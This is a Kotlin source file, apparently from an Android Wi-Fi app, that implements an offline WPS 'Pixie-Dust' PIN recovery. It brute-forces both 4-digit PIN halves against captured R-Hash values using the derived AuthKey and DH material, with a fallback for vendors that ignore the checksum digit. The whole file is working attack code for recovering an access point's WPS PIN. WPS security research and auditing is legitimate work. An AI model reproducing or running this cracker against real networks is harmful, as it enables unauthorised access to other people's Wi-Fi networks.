package com.whyfi.app.usbmon

/**
 * 🪄 The offline WPS PIN recovery (Pixie-Dust round,
 * docs/superpowers/specs/2026-12-31-pixie-dust-design.md): the registrar's
 * R-Hash1/R-Hash2 (M4/M6) are HMACs over the two PIN halves with material
 * the enrollee legitimately holds once M2's key schedule is derived
 * (AuthKey, DHKey, both public keys, and R-SNonce1/2 decrypted from the
 * M4/M6 Encrypted Settings with our KeyWrapKey). Brute-forcing the two
 * 4-digit halves is 2 × 10,000 HMACs — effectively instant, on the phone.
 *
 * The classic "pixie dust" weakness classes (zero or degenerate registrar
 * nonces) are covered trivially: whatever the nonces decrypt to, the
 * halves are brute-forced against the hashes directly.
 */
object WpsPixie {

    data class Material(
        val keys: WpsCrypto.Keys,
        val pke: ByteArray,
        val pkr: ByteArray,
        val dhKey: ByteArray,
        val rHash1: ByteArray,
        val rHash2: ByteArray,
        val rSNonce1: ByteArray,
        val rSNonce2: ByteArray,
    )

    /** Recovers the 8-digit PIN, or null when no candidate satisfies both
     *  halves (wrong material, or the AP's hashes do not correspond to a
     *  checksum-valid PIN — some vendors ignore the checksum; those are
     *  handled by [recoverPinUnchecked]). */
    fun recoverPin(m: Material): String? {
        val first = half(m, m.rHash1, m.rSNonce1) ?: return null
        // The second half's last digit is the checksum over the full PIN:
        // only the 1000 combinations that satisfy it are tried first.
        for (second4 in 0..999) {
            val pin = first + "%03d".format(second4) + Wps.pinChecksum(first + "%03d".format(second4))
            if (verifyHalf(m, m.rHash2, m.rSNonce2, pin.substring(4))) return pin
        }
        return recoverPinUnchecked(m, first)
    }

    /** Vendors that ignore the checksum digit: try all 10^4 second halves
     *  and report the half that verified verbatim (its last digit is the
     *  vendor's, not the standard checksum). */
    private fun recoverPinUnchecked(m: Material, first: String): String? {
        for (second in 0..9999) {
            val half = "%04d".format(second)
            if (verifyHalf(m, m.rHash2, m.rSNonce2, half)) return first + half
        }
        return null
    }

    /** Recover ONE half (the probe's M4 gives the first, an M6 the second). */
    fun recoverHalf(m: Material, hash: ByteArray, nonce: ByteArray): String? {
        for (i in 0..9999) {
            val s = "%04d".format(i)
            if (verifyHalf(m, hash, nonce, s)) return s
        }
        return null
    }

    private fun half(m: Material, hash: ByteArray, nonce: ByteArray): String? =
        recoverHalf(m, hash, nonce)

    private fun verifyHalf(m: Material, hash: ByteArray, nonce: ByteArray, pinHalf: String): Boolean =
        java.security.MessageDigest.isEqual(
            hash,
            WpsCrypto.hmac256(m.keys.authKey, nonce + pinHalf.toByteArray() + m.pke + m.pkr + m.dhKey),
        )
}
